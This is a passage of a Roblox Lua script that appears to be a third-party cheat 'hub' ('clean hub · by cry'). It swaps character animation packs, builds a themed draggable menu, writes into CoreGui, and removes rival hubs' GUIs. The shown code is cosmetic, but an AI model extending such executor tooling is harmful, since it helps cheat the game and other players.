			run="rbxassetid://1083216690",
			jump="rbxassetid://1083218792",
			fall="rbxassetid://1083189019",
			climb="rbxassetid://1083182000",
			swim="rbxassetid://1083195517",
			swimidle="rbxassetid://1083195517",
		},
		["Rthro"]={
			idle1="rbxassetid://2510196951",
			idle2="rbxassetid://2510196951",
			walk="rbxassetid://2510202577",
			run="rbxassetid://2510198475",
			jump="rbxassetid://2510197830",
			fall="rbxassetid://2510195892",
			climb="rbxassetid://2510192778",
			swim="rbxassetid://2510196951",
			swimidle="rbxassetid://2510196951",
		},
		["Stylish"]={
			idle1="rbxassetid://616136790",
			idle2="rbxassetid://616136790",
			walk="rbxassetid://616146177",
			run="rbxassetid://616140816",
			jump="rbxassetid://616139451",
			fall="rbxassetid://616134815",
			climb="rbxassetid://616133594",
			swim="rbxassetid://616136790",
			swimidle="rbxassetid://616136790",
		},
	}
	ANIM_PACKS["Adidas Sports"]={
		idle1="rbxassetid://18537376492",
		idle2="rbxassetid://18537371272",
		walk="rbxassetid://18537392113",
		run="rbxassetid://18537384940",
		jump="rbxassetid://18537380791",
		fall="rbxassetid://18537367238",
		climb="rbxassetid://18537363391",
		swim="rbxassetid://18537389531",
		swimidle="rbxassetid://18537387180",
	}
	ANIM_PACKS["Adidas Community"]={
		idle1="rbxassetid://122257458498464",
		idle2="rbxassetid://102357151005774",
		walk="rbxassetid://122150855457006",
		run="rbxassetid://82598234841035",
		jump="rbxassetid://75290611992385",
		fall="rbxassetid://98600215928904",
		climb="rbxassetid://88763136693023",
		swim="rbxassetid://133308483266208",
		swimidle="rbxassetid://109346520324160",
	}
	ANIM_PACKS["Adidas Aura"]={
		idle1="rbxassetid://110211186840347",
		idle2="rbxassetid://114191137265065",
		walk="rbxassetid://83842218823011",
		run="rbxassetid://118320322718866",
		jump="rbxassetid://109996626521204",
		fall="rbxassetid://95603166884636",
		climb="rbxassetid://97824616490448",
		swim="rbxassetid://134530128383903",
		swimidle="rbxassetid://94922130551805",
	}
	ANIM_PACKS["Wicked Popular"]={
		idle1="rbxassetid://118832222982049",
		idle2="rbxassetid://76049494037641",
		walk="rbxassetid://92072849924640",
		run="rbxassetid://72301599441680",
		jump="rbxassetid://104325245285198",
		fall="rbxassetid://121152442762481",
		climb="rbxassetid://131326830509784",
		swim="rbxassetid://99384245425157",
		swimidle="rbxassetid://113199415118199",
	}
	ANIM_PACKS["Dancing Through Life"]={
		idle1="rbxassetid://92849173543269",
		idle2="rbxassetid://132238900951109",
		walk="rbxassetid://73718308412641",
		run="rbxassetid://135515454877967",
		jump="rbxassetid://78508480717326",
		fall="rbxassetid://78147885297412",
		climb="rbxassetid://129447497744818",
		swim="rbxassetid://110657013921774",
		swimidle="rbxassetid://129183123083281",
	}
	ANIM_PACKS["Catwalk Glam"]={
		idle1="rbxassetid://133806214992291",
		idle2="rbxassetid://94970088341563",
		walk="rbxassetid://109168724482748",
		run="rbxassetid://81024476153754",
		jump="rbxassetid://116936326516985",
		fall="rbxassetid://92294537340807",
		climb="rbxassetid://119377220967554",
		swim="rbxassetid://134591743181628",
		swimidle="rbxassetid://98854111361360",
	}
	ANIM_PACKS["No Boundaries"]={
		idle1="rbxassetid://18747067405",
		idle2="rbxassetid://18747063918",
		walk="rbxassetid://18747074203",
		run="rbxassetid://18747070484",
		jump="rbxassetid://18747069148",
		fall="rbxassetid://18747062535",
		climb="rbxassetid://18747060903",
		swim="rbxassetid://18747073181",
		swimidle="rbxassetid://18747071682",
	}
	ANIM_PACKS["Amazon Unboxed"]={
		idle1="rbxassetid://98281136301627",
		idle2="rbxassetid://98281136301627",
		walk="rbxassetid://90478085024465",
		run="rbxassetid://134824450619865",
		jump="rbxassetid://121454505477205",
		fall="rbxassetid://94788218468396",
		climb="rbxassetid://121145883950231",
		swim="rbxassetid://105962919001086",
		swimidle="rbxassetid://129126268464847",
	}
	ANIM_PACKS["NFL"]={
		idle1="rbxassetid://92080889861410",
		idle2="rbxassetid://74451233229259",
		walk="rbxassetid://110358958299415",
		run="rbxassetid://117333533048078",
		jump="rbxassetid://119846112151352",
		fall="rbxassetid://129773241321032",
		climb="rbxassetid://134630013742019",
		swim="rbxassetid://132697394189921",
		swimidle="rbxassetid://79090109939093",
	}
	ANIM_PACKS["Mage"]={
		idle1="rbxassetid://10921144709",
		idle2="rbxassetid://10921145797",
		walk="rbxassetid://10921152678",
		run="rbxassetid://10921148209",
		jump="rbxassetid://10921149743",
		fall="rbxassetid://10921148939",
		climb="rbxassetid://10921143404",
		swim="rbxassetid://10921150788",
		swimidle="rbxassetid://10921151661",
	}
	ANIM_PACKS["Superhero"]={
		idle1="rbxassetid://10921288909",
		idle2="rbxassetid://10921290167",
		walk="rbxassetid://10921298616",
		run="rbxassetid://10921291831",
		jump="rbxassetid://10921294559",
		fall="rbxassetid://10921293373",
		climb="rbxassetid://10921286911",
		swim="rbxassetid://10921295495",
		swimidle="rbxassetid://10921297391",
	}
	ANIM_PACKS["Robot"]={
		idle1="rbxassetid://616088211",
		idle2="rbxassetid://616089559",
		walk="rbxassetid://616095330",
		run="rbxassetid://616091570",
		jump="rbxassetid://616090535",
		fall="rbxassetid://616087089",
		climb="rbxassetid://616086039",
		swim="rbxassetid://616092998",
		swimidle="rbxassetid://616094091",
	}
	ANIM_PACKS["Bubbly"]={
		idle1="rbxassetid://910004836",
		idle2="rbxassetid://910009958",
		walk="rbxassetid://910034870",
		run="rbxassetid://910025107",
		jump="rbxassetid://910016857",
		fall="rbxassetid://910001910",
		climb="rbxassetid://909997997",
		swim="rbxassetid://910028158",
		swimidle="rbxassetid://910030921",
	}
	ANIM_PACKS["Cartoon"]={
		idle1="rbxassetid://742637544",
		idle2="rbxassetid://742638445",
		walk="rbxassetid://742640026",
		run="rbxassetid://742638842",
		jump="rbxassetid://742637942",
		fall="rbxassetid://742637151",
		climb="rbxassetid://742636889",
		swim="rbxassetid://742639220",
		swimidle="rbxassetid://742639812",
	}
	ANIM_PACKS["Ninja"]={
		idle1="rbxassetid://656117400",
		idle2="rbxassetid://656117400",
		walk="rbxassetid://656121766",
		run="rbxassetid://656118852",
		jump="rbxassetid://656117878",
		fall="rbxassetid://656115606",
		climb="rbxassetid://656114359",
		swim="rbxassetid://656119721",
		swimidle="rbxassetid://656121397",
	}
	ANIM_PACKS["Levitate"]={
		idle1="rbxassetid://616006778",
		idle2="rbxassetid://616006778",
		walk="rbxassetid://616013216",
		run="rbxassetid://616013216",
		jump="rbxassetid://616008936",
		fall="rbxassetid://616005863",
		climb="rbxassetid://616003713",
		swim="rbxassetid://616011509",
		swimidle="rbxassetid://616012453",
	}
	local ANIM_PACK_ORDER={
		{"OFF","OFF"},
		{"Adidas Sports","Adidas Sports"},
		{"Adidas Community","Adidas Community"},
		{"Adidas Aura","Adidas Aura"},
		{"Amazon Unboxed","Amazon Unboxed"},
		{"Astronaut","Astronaut"},
		{"Bubbly","Bubbly"},
		{"Cartoon","Cartoon"},
		{"Catwalk Glam","Catwalk Glam"},
		{"Dancing Through Life","Dancing Through Life"},
		{"Elder","Elder"},
		{"Knight","Knight"},
		{"Levitate","Levitate"},
		{"Mage","Mage"},
		{"NFL","NFL"},
		{"Ninja","Ninja"},
		{"No Boundaries","No Boundaries"},
		{"Pirate","Pirate"},
		{"Robot","Robot"},
		{"Rthro","Rthro"},
		{"Stylish","Stylish"},
		{"Superhero","Superhero"},
		{"Toy","Toy"},
		{"Vampire","Vampire"},
		{"Werewolf","Werewolf"},
		{"Wicked Popular","Wicked Popular"},
		{"Zombie","Zombie"},
	}
	local function isPackAnim(id)
		for _,pack in pairs(ANIM_PACKS)do
			for _,v in pairs(pack)do
				if v==id then
					return true
				end
			end
		end
		return false
	end
	local function saveOriginalAnims(char)
		local animate=char:FindFirstChild("Animate")
		if not animate then
			return
		end
		local function g(obj)
			return obj and obj.AnimationId or nil
		end
		local ids={
			idle1=g(animate.idle and animate.idle.Animation1),
			idle2=g(animate.idle and animate.idle.Animation2),
			walk=g(animate.walk and animate.walk.WalkAnim),
			run=g(animate.run and animate.run.RunAnim),
			jump=g(animate.jump and animate.jump.JumpAnim),
			fall=g(animate.fall and animate.fall.FallAnim),
			climb=g(animate.climb and animate.climb.ClimbAnim),
			swim=g(animate.swim and animate.swim.Swim),
			swimidle=g(animate.swimidle and animate.swimidle.SwimIdle),
		}
		if not isPackAnim(ids.walk)then
			Anim.original=ids
		end
	end
	local function applyAnimPack(packName)
		Anim.current=packName
		if UI.animLabel then
			UI.animLabel.Text=displayModeName(packName)
		end
		local char=LP.Character
		local animate=char and char:FindFirstChild("Animate")
		if packName=="OFF"then
			if Anim.original and animate then
				local function setId(obj,id)
					if obj and id then
						obj.AnimationId=id
					end
				end
				setId(animate.idle and animate.idle.Animation1,Anim.original.idle1)
				setId(animate.idle and animate.idle.Animation2,Anim.original.idle2)
				setId(animate.walk and animate.walk.WalkAnim,Anim.original.walk)
				setId(animate.run and animate.run.RunAnim,Anim.original.run)
				setId(animate.jump and animate.jump.JumpAnim,Anim.original.jump)
				setId(animate.fall and animate.fall.FallAnim,Anim.original.fall)
				setId(animate.climb and animate.climb.ClimbAnim,Anim.original.climb)
				setId(animate.swim and animate.swim.Swim,Anim.original.swim)
				setId(animate.swimidle and animate.swimidle.SwimIdle,Anim.original.swimidle)
			end
		else
			local pack=ANIM_PACKS[packName]
			if not pack then
				return
			end
			if not Anim.original and char then
				saveOriginalAnims(char)
			end
			if animate then
				local function setId(obj,id)
					if obj and id then
						obj.AnimationId=id
					end
				end
				setId(animate.idle and animate.idle.Animation1,pack.idle1)
				setId(animate.idle and animate.idle.Animation2,pack.idle2)
				setId(animate.walk and animate.walk.WalkAnim,pack.walk)
				setId(animate.run and animate.run.RunAnim,pack.run)
				setId(animate.jump and animate.jump.JumpAnim,pack.jump)
				setId(animate.fall and animate.fall.FallAnim,pack.fall)
				setId(animate.climb and animate.climb.ClimbAnim,pack.climb)
				setId(animate.swim and animate.swim.Swim,pack.swim)
				setId(animate.swimidle and animate.swimidle.SwimIdle,pack.swimidle)
			end
		end
		if char and animate then
			local hum=char:FindFirstChildOfClass("Humanoid")
			if hum then
				for _,track in ipairs(hum:GetPlayingAnimationTracks())do
					pcall(function()
						track:Stop(0)
					end)
				end
			end
			pcall(function()
				animate.Disabled=true
				task.wait()
				animate.Disabled=false
			end)
			if hum then
				pcall(function()
					hum:ChangeState(Enum.HumanoidStateType.Running)
				end)
			end
		end
	end
	local function startAnimPack(packName)
		local char=LP.Character
		if char then
			saveOriginalAnims(char)
		end
		applyAnimPack(packName)
		Anim.current=packName
	end
	local function stopAnimPack()
		Anim.current="OFF"
		if UI.animLabel then
			UI.animLabel.Text=displayModeName("OFF")
		end
		applyAnimPack("OFF")
	end
	LP.CharacterAdded:Connect(function(char)
		task.wait(0.2)
		if Anim.current~="OFF"and ANIM_PACKS[Anim.current]then
			saveOriginalAnims(char)
			applyAnimPack(Anim.current)
		end
	end)
	Anim.start=startAnimPack
	Anim.stop=stopAnimPack
	Anim.order=ANIM_PACK_ORDER
end
local WHITE_PURE=Color3.fromRGB(255,255,255)
local BLACK_PURE=Color3.fromRGB(0,0,0)
local C
do
	local RED=Color3.fromRGB(255,34,51)
	local RED_SOFT=Color3.fromRGB(255,92,106)
	local LIGHT=Color3.fromRGB(240,228,230)
	local ROW_BG=Color3.fromRGB(10,2,4)
	local ROW_BORDER=Color3.fromRGB(110,16,28)
	local INP_BG=Color3.fromRGB(16,4,6)
	C={
		topBg=BLACK_PURE,topTitle=WHITE_PURE,
		topBtn=WHITE_PURE,
		sectionTxt=RED_SOFT,rowBg=ROW_BG,rowBorder=ROW_BORDER,
		rowLabel=LIGHT,inputBg=INP_BG,inputBorder=ROW_BORDER,
		inputFocus=RED,inputTxt=WHITE_PURE,
		pillOff=Color3.fromRGB(40,10,14),pillOn=RED,
		dotOff=Color3.fromRGB(150,120,126),dotOn=WHITE_PURE,
		pillBorder=ROW_BORDER,
		modeBtnBg=ROW_BG,chipBg=INP_BG,chipBorder=ROW_BORDER,
		chipTxt=LIGHT,
		btnBg=ROW_BG,btnBorder=ROW_BORDER,
		btnTxt=LIGHT,btnHov=Color3.fromRGB(40,8,12),
		accent=RED,
		red=RED,redSoft=RED_SOFT,
		modeOn=Color3.fromRGB(200,16,36),
		subTxt=Color3.fromRGB(196,150,156),
	}
	Theme.tbl(C)
end
local playerGui=LP:WaitForChild("PlayerGui")
local guiContainers={playerGui}
pcall(function()
	table.insert(guiContainers,game:GetService("CoreGui"))
end)
for _,container in ipairs(guiContainers)do
	pcall(function()
		for _,child in ipairs(container:GetChildren())do
			if child:IsA("ScreenGui")and(child.Name:match("^CleanHub")or child.Name:match("^RealScam")
				or child.Name:match("^ResselmyV%d")
				or child.Name=="ResselmyFloatingUI"or child.Name=="ResselmyIntro")then
				pcall(function()
					child:Destroy()
				end)
			end
		end
	end)
end
local gui=Instance.new("ScreenGui")
gui.Name="CleanHubV1"
gui.ResetOnSpawn=false
gui.DisplayOrder=10
gui.IgnoreGuiInset=true
gui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
gui.Parent=playerGui
local floatingGui=Instance.new("ScreenGui")
floatingGui.Name="CleanHubFloatingUI"
floatingGui.ResetOnSpawn=false
floatingGui.DisplayOrder=11
floatingGui.IgnoreGuiInset=true
floatingGui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
floatingGui.Parent=playerGui
local uiScaleObj=Instance.new("UIScale",gui)
local isMobileDevice=UIS.TouchEnabled and not UIS.KeyboardEnabled
local deviceScale=isMobileDevice and 0.84 or 1
local uiScalePercent,buttonScalePercent,stealScalePercent=100,100,100
local stealScaleObj=nil
uiScaleObj.Scale=deviceScale*uiScalePercent/100
local function mkCorner(p,r)
	local c=Instance.new("UICorner",p)
	c.CornerRadius=UDim.new(0,r or 6)
	return c
end
local function mkStroke(p,col,th)
	local s=Instance.new("UIStroke",p)
	s.Color=col
	s.Thickness=th or 1
	s.ApplyStrokeMode=Enum.ApplyStrokeMode.Border
	return s
end
local function makeDragHandle(handle,target,onEnd)
	handle.Active=true
	local dragging,dragInput,dragStart,startPos=false,nil,nil,nil
	handle.InputBegan:Connect(function(input)
		if State.uiLocked then
			return
		end
		local t=input.UserInputType
		if t~=Enum.UserInputType.MouseButton1 and t~=Enum.UserInputType.Touch then
			return
		end
		dragging,dragInput=true,input
		dragStart,startPos=input.Position,target.Position
	end)
	UIS.InputChanged:Connect(function(input)
		if not dragging or not dragInput then
			return
		end
		local isMouse=dragInput.UserInputType==Enum.UserInputType.MouseButton1
			and input.UserInputType==Enum.UserInputType.MouseMovement
		local isTouch=dragInput.UserInputType==Enum.UserInputType.Touch and input==dragInput
		if not isMouse and not isTouch then
			return
		end
		local d=input.Position-dragStart
		target.Position=UDim2.new(startPos.X.Scale,startPos.X.Offset+d.X,startPos.Y.Scale,startPos.Y.Offset+d.Y)
	end)
	UIS.InputEnded:Connect(function(input)
		if not dragging or not dragInput then
			return
		end
		local ended=input==dragInput
			or(dragInput.UserInputType==Enum.UserInputType.MouseButton1 and input.UserInputType==Enum.UserInputType.MouseButton1)
		if ended then
			dragging,dragInput=false,nil
			if onEnd then
				onEnd()
			end
		end
	end)
end
local function makeDraggableBar(frame,onEnd,followsMenuScale)
	local dragging,dragStart,startPos=false,nil,nil
	local function clampToScreen()
		local camera=workspace.CurrentCamera
		if not camera then
			return
		end
		local viewport,absPos,absSize=camera.ViewportSize,frame.AbsolutePosition,frame.AbsoluteSize
		local x=math.clamp(absPos.X,0,math.max(0,viewport.X-absSize.X))
		local y=math.clamp(absPos.Y,0,math.max(0,viewport.Y-absSize.Y))
		local scale=followsMenuScale==false and 1 or math.max(uiScaleObj.Scale,0.01)
		if x~=absPos.X or y~=absPos.Y then
			local pos=frame.Position
			frame.Position=UDim2.new(pos.X.Scale,pos.X.Offset+(x-absPos.X)/scale,
				pos.Y.Scale,pos.Y.Offset+(y-absPos.Y)/scale)
		end
	end
	frame.InputBegan:Connect(function(input)
		if State.uiLocked then
			return
		end
		if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
			dragging=true
			dragStart=input.Position
			startPos=frame.Position
			input.Changed:Connect(function()
				if input.UserInputState==Enum.UserInputState.End then
					dragging=false
					clampToScreen()
					if onEnd then
						onEnd()
					end
				end
			end)
		end
	end)
	frame.InputChanged:Connect(function(input)
		if dragging and(input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch)then
			local delta=input.Position-dragStart
			local scale=followsMenuScale==false and 1 or math.max(uiScaleObj.Scale,0.01)
			frame.Position=UDim2.new(startPos.X.Scale,startPos.X.Offset+delta.X/scale,
				startPos.Y.Scale,startPos.Y.Offset+delta.Y/scale)
		end
	end)
end
local function makeDraggable(frame)
	local dragging,dragInput,dragStart,startPos=false,nil,nil,nil
	frame.InputBegan:Connect(function(inp)
		if State.uiLocked or State.editMode then
			return
		end
		if inp.UserInputType~=Enum.UserInputType.MouseButton1 and inp.UserInputType~=Enum.UserInputType.Touch then
			return
		end
		dragging=true
		dragStart=inp.Position
		startPos=frame.Position
		inp.Changed:Connect(function()
			if inp.UserInputState==Enum.UserInputState.End then
				dragging=false
				task.spawn(Positions.savePanel)
			end
		end)
	end)
	frame.InputChanged:Connect(function(inp)
		if inp.UserInputType==Enum.UserInputType.MouseMovement or inp.UserInputType==Enum.UserInputType.Touch then
			dragInput=inp
		end
	end)
	UIS.InputChanged:Connect(function(inp)
		if inp==dragInput and dragging and not State.uiLocked and not State.editMode then
			local delta=inp.Position-dragStart
			frame.Position=UDim2.new(
				startPos.X.Scale,startPos.X.Offset+delta.X,
				startPos.Y.Scale,startPos.Y.Offset+delta.Y
			)
			task.spawn(Positions.savePanel)
		end
	end)
end
toggleBar=Instance.new("Frame",gui)
toggleBar.Name="CleanHubToggle"
toggleBar.Size=UDim2.new(0,160,0,42)
toggleBar.Position=UDim2.new(0,16,0,58)
if hasSavedPanel and Positions.panel and type(Positions.panel.toggle)=="table"then
	local p=Positions.panel.toggle
	if type(p.XScale)=="number"
		and type(p.XOffset)=="number"
		and type(p.YScale)=="number"
		and type(p.YOffset)=="number"then
		toggleBar.Position=UDim2.new(p.XScale,p.XOffset,p.YScale,p.YOffset)
	end
end
toggleBar.BackgroundColor3=BLACK_PURE
toggleBar.BackgroundTransparency=0
toggleBar.BorderSizePixel=0
toggleBar.ClipsDescendants=true
toggleBar.Active=true
toggleBar.Visible=false
toggleBar.ZIndex=20
Instance.new("UICorner",toggleBar).CornerRadius=UDim.new(1,0)
do
	local miniTitle=Instance.new("TextLabel",toggleBar)
	miniTitle.Name="MiniTitle"
	miniTitle.AnchorPoint=Vector2.new(0.5,0.5)
	miniTitle.Size=UDim2.new(1,-20,1,0)
	miniTitle.Position=UDim2.new(0.5,0,0.5,0)
	miniTitle.BackgroundTransparency=1
	miniTitle.RichText=true
	miniTitle.Text='clean <font color="#FF2233">hub</font>'
	miniTitle.TextColor3=Color3.fromRGB(255,240,242)
	miniTitle.Font=Enum.Font.GothamBlack
	miniTitle.TextSize=17
	miniTitle.ZIndex=21
	local miniEdge=Instance.new("UIStroke",toggleBar)
	miniEdge.ApplyStrokeMode=Enum.ApplyStrokeMode.Border
	miniEdge.Color=Color3.fromRGB(255,255,255)
	miniEdge.Thickness=1.5
	local miniEdgeGrad=Instance.new("UIGradient",miniEdge)
	miniEdgeGrad.Color=ColorSequence.new({
		ColorSequenceKeypoint.new(0,Color3.fromRGB(255,34,51)),
		ColorSequenceKeypoint.new(0.5,Color3.fromRGB(255,205,210)),
		ColorSequenceKeypoint.new(1,Color3.fromRGB(120,0,14)),
	})
	task.spawn(function()
		while toggleBar.Parent do
			if toggleBar.Visible then
				miniEdgeGrad.Rotation=(miniEdgeGrad.Rotation+4)%360
			end
			task.wait(0.03)
		end
	end)
end
local clickButton=Instance.new("TextButton",toggleBar)
clickButton.Size=UDim2.new(1,0,1,0)
clickButton.BackgroundTransparency=1
clickButton.Text=""
clickButton.ZIndex=22
clickButton.AutoButtonColor=false
makeDraggableBar(toggleBar,Positions.savePanel)
local WIN_W=360
local WIN_H=440
local LEFT_PANEL_W=0
local TITLE_H=28
mainOuter=Instance.new("Frame",gui)
mainOuter.Name="MainOuter"
mainOuter.Size=UDim2.new(0,WIN_W,0,WIN_H)
mainOuter.Position=UDim2.new(0,10,0,85)
if hasSavedPanel and Positions.panel and type(Positions.panel.menu)=="table"then
	local p=Positions.panel.menu
	if type(p.XScale)=="number"
		and type(p.XOffset)=="number"
		and type(p.YScale)=="number"
		and type(p.YOffset)=="number"then
		mainOuter.Position=UDim2.new(p.XScale,p.XOffset,p.YScale,p.YOffset)
	end
end
mainOuter.BackgroundTransparency=1
mainOuter.BorderSizePixel=0
mainOuter.ClipsDescendants=true
mkCorner(mainOuter,8)
local mainEdge=mkStroke(mainOuter,WHITE_PURE,1.6)
mainEdge.Transparency=0.05
local mainEdgeGrad=Instance.new("UIGradient",mainEdge)
mainEdgeGrad.Color=ColorSequence.new({
	ColorSequenceKeypoint.new(0,Theme.c(255,34,51)),
	ColorSequenceKeypoint.new(0.3,Theme.c(255,205,210)),
	ColorSequenceKeypoint.new(0.55,Theme.c(120,0,14)),
	ColorSequenceKeypoint.new(0.8,Theme.c(255,34,51)),
	ColorSequenceKeypoint.new(1,Theme.c(120,0,14)),
})
task.spawn(function()
	while mainOuter.Parent do
		if mainOuter.Visible then
			mainEdgeGrad.Rotation=(mainEdgeGrad.Rotation+2)%360
		end
		task.wait(0.03)
	end
end)
local MENU_BG_T=0
local MENU_BACK_T=0
local bgBack=Instance.new("Frame",mainOuter)
bgBack.Name="MenuBackdrop"
bgBack.Size=UDim2.new(1,0,1,0)
bgBack.BackgroundColor3=Color3.fromRGB(0,0,0)
bgBack.BackgroundTransparency=MENU_BACK_T
bgBack.BorderSizePixel=0
bgBack.ZIndex=1
mkCorner(bgBack,8)
local bgImage=Instance.new("ImageLabel",mainOuter)
bgImage.Name="MenuBackground"
bgImage.Size=UDim2.new(1,0,1,0)
bgImage.Position=UDim2.new(0,0,0,0)
bgImage.BackgroundTransparency=1
bgImage.BorderSizePixel=0
bgImage.Image=""
bgImage.ScaleType=Enum.ScaleType.Crop
bgImage.ImageTransparency=1
bgImage.ZIndex=2
mkCorner(bgImage,8)
local bgImageTween=nil
local menuShown=mainOuter.Visible
local menuHideToken=0
local menuHideTweens={}
local function cancelMenuTweens()
	for _,tw in ipairs(menuHideTweens)do
		pcall(function()
			tw:Cancel()
		end)
	end
	table.clear(menuHideTweens)
	if bgImageTween then
		pcall(function()
			bgImageTween:Cancel()
		end)
		bgImageTween=nil
	end
end
local function restoreMenuBackground()
	mainOuter.BackgroundColor3=Color3.fromRGB(0,0,0)
	if mainOuter.BackgroundTransparency~=MENU_BACK_T then
		mainOuter.BackgroundTransparency=MENU_BACK_T
	end
	if bgBack.BackgroundTransparency~=MENU_BACK_T then
		bgBack.BackgroundTransparency=MENU_BACK_T
	end
	local want=bgImage.Image~=""and MENU_BG_T or 1
	if bgImage.ImageTransparency~=want then
		bgImage.ImageTransparency=want
	end
end
local function finishHide(token)
	if token~=menuHideToken or menuShown then
		return
	end
	table.clear(menuHideTweens)
	mainOuter.Visible=false
	toggleBar.Visible=true
end
local function fadeMenu(show)
	menuHideToken+=1
	cancelMenuTweens()
	if show then
		menuShown=true
		toggleBar.Visible=false
		mainOuter.Visible=true
		restoreMenuBackground()
	else
		menuShown=false
		local token=menuHideToken
		local info=TweenInfo.new(0.2)
		local ok=pcall(function()
			menuHideTweens={
				TweenService:Create(mainOuter,info,{BackgroundTransparency=1}),
				TweenService:Create(bgBack,info,{BackgroundTransparency=1}),
				TweenService:Create(bgImage,info,{ImageTransparency=1}),
			}
			for _,tw in ipairs(menuHideTweens)do
				tw:Play()
			end
		end)
		if ok then
			task.delay(0.22,finishHide,token)
		else
			finishHide(token)
		end
	end
end
local function guardMenuBackground()
	if menuShown and mainOuter.Visible then
		restoreMenuBackground()
	end
end
mainOuter:GetPropertyChangedSignal("BackgroundTransparency"):Connect(guardMenuBackground)
bgBack:GetPropertyChangedSignal("BackgroundTransparency"):Connect(guardMenuBackground)
bgImage:GetPropertyChangedSignal("ImageTransparency"):Connect(guardMenuBackground)
mainOuter:GetPropertyChangedSignal("Visible"):Connect(function()
	if mainOuter.Visible then
		menuShown=true
		restoreMenuBackground()
	end
end)
task.spawn(function()
	while mainOuter.Parent do
		task.wait(0.25)
		pcall(guardMenuBackground)
	end
end)
if mainOuter.Visible then
	restoreMenuBackground()
end
local function applyMenuBackground(index)
	if index then
		if Xmas.on and Xmas.remove then
			pcall(Xmas.remove)
		end
		Theme.set(index)
	end
	local cfg={id=Theme.bg(),label=Theme.list[Theme.i].n}
	if bgImageTween then
		pcall(function()
			bgImageTween:Cancel()
		end)
		bgImageTween=nil
	end
	bgImage.Image=cfg.id
	bgImage.ImageTransparency=(cfg.id~=""and menuShown)and MENU_BG_T or 1
	if cfg.id~=""then
		task.spawn(function()
			pcall(function()
				ContentProvider:PreloadAsync({cfg.id})
			end)
		end)
	end
	for _,ref in pairs(UI.stack)do
		if ref.image then
			ref.image.Image=cfg.id
			ref.image.Visible=cfg.id~=""
		end
	end
	if UI.setBackgroundPreview then
		UI.setBackgroundPreview(cfg.id,cfg.label)
	end
	local isXmas=Theme.list[Theme.i].xmas==true
	if isXmas and not Xmas.on and Xmas.apply then
		pcall(Xmas.apply)
	elseif not isXmas and Xmas.on and Xmas.remove then
		pcall(Xmas.remove)
	end
	if UI.toggles.xmas then
		UI.toggles.xmas(isXmas)
	end
end
task.spawn(function()
	local order={Theme.list[Theme.i]}
	for _,t in ipairs(Theme.list)do
		if t~=order[1]then
			order[#order+1]=t
		end
	end
	for _,t in ipairs(order)do
		local id="rbxassetid://"..t.bg
		local probe=Instance.new("ImageLabel")
		probe.Size=UDim2.fromOffset(2,2)
		probe.BackgroundTransparency=1
		probe.ImageTransparency=0.98
		probe.ZIndex=0
		probe.Image=id
		probe.Parent=gui
		pcall(function()
			ContentProvider:PreloadAsync({probe})
		end)
		local deadline=tick()+4
		while not probe.IsLoaded and tick()<deadline do
			task.wait(0.1)
		end
		if probe.IsLoaded then
			t.img=id
			if t==Theme.list[Theme.i]then
				applyMenuBackground()
			end
		end
		probe:Destroy()
	end
end)
local titleBar=Instance.new("Frame",mainOuter)
titleBar.Size=UDim2.new(1,-LEFT_PANEL_W,0,TITLE_H)
titleBar.Position=UDim2.new(0,LEFT_PANEL_W,0,0)
titleBar.BackgroundColor3=C.topBg
titleBar.BackgroundTransparency=1
titleBar.BorderSizePixel=0
titleBar.ZIndex=5
local titleLbl=Instance.new("TextLabel",titleBar)
titleLbl.Name="MenuTitle"
titleLbl.Size=UDim2.new(0,140,1,0)
titleLbl.Position=UDim2.new(0,8,0,0)
titleLbl.BackgroundTransparency=1
titleLbl.RichText=true
titleLbl.Text='clean <font color="#FF2233">hub</font> <font size="8" color="#A0A0AA">· by cry</font>'
titleLbl.TextColor3=C.topTitle
titleLbl.Font=Enum.Font.GothamBlack
titleLbl.TextSize=13
titleLbl.TextXAlignment=Enum.TextXAlignment.Left
titleLbl.TextStrokeColor3=BLACK_PURE
titleLbl.TextStrokeTransparency=0
titleLbl.ZIndex=6
local titleLine=Instance.new("Frame",titleBar)
titleLine.Size=UDim2.new(1,-16,0,1)
titleLine.Position=UDim2.new(0,8,1,-1)
titleLine.BackgroundColor3=C.red
titleLine.BorderSizePixel=0
titleLine.ZIndex=6
local titleLineGrad=Instance.new("UIGradient",titleLine)
titleLineGrad.Transparency=NumberSequence.new({
	NumberSequenceKeypoint.new(0,0.1),
	NumberSequenceKeypoint.new(0.6,0.5),
	NumberSequenceKeypoint.new(1,1),
})
local lockBtn=Instance.new("TextButton",titleBar)
lockBtn.Name="LockButton"
lockBtn.Size=UDim2.new(0,44,0,18)
lockBtn.Position=UDim2.new(1,-74,0.5,-9)
lockBtn.BackgroundColor3=C.modeBtnBg
lockBtn.BorderSizePixel=0
lockBtn.Text=State.uiLocked and"LOCKED"or"UNLOCKED"
lockBtn.TextColor3=C.topBtn
lockBtn.Font=Enum.Font.GothamBold
lockBtn.TextSize=7
lockBtn.ZIndex=7
mkCorner(lockBtn,4)
mkStroke(lockBtn,C.chipBorder,1)
local function refreshHeaderLock()
	lockBtn.Text=State.uiLocked and"LOCKED"or"UNLOCKED"
	lockBtn.TextColor3=State.uiLocked and C.redSoft or C.topBtn
end
refreshHeaderLock()
lockBtn.Activated:Connect(function()
	State.uiLocked=not State.uiLocked
	refreshHeaderLock()
	if UI.toggles.lockUI then
		UI.toggles.lockUI(State.uiLocked)
	end
	Config.request()
end)
local closeBtn=Instance.new("TextButton",titleBar)
closeBtn.Name="CloseButton"
closeBtn.Size=UDim2.new(0,18,0,18)
closeBtn.Position=UDim2.new(1,-24,0.5,-9)
closeBtn.BackgroundColor3=C.modeBtnBg
closeBtn.BorderSizePixel=0
closeBtn.Text="×"
closeBtn.TextColor3=C.topBtn
closeBtn.Font=Enum.Font.GothamBlack
closeBtn.TextSize=12
closeBtn.ZIndex=7
mkCorner(closeBtn,4)
mkStroke(closeBtn,C.chipBorder,1)
closeBtn.MouseEnter:Connect(function()
	TweenService:Create(closeBtn,TweenInfo.new(0.1),{TextColor3=C.red}):Play()
end)
closeBtn.MouseLeave:Connect(function()
	TweenService:Create(closeBtn,TweenInfo.new(0.1),{TextColor3=C.topBtn}):Play()
end)
closeBtn.MouseButton1Click:Connect(function()
	State.guiVisible=false
	fadeMenu(false)
	Config.request()
end)
makeDragHandle(titleBar,mainOuter,Positions.savePanel)
makeDragHandle(bgImage,mainOuter,Positions.savePanel)
local CONTENT_Y=TITLE_H+1
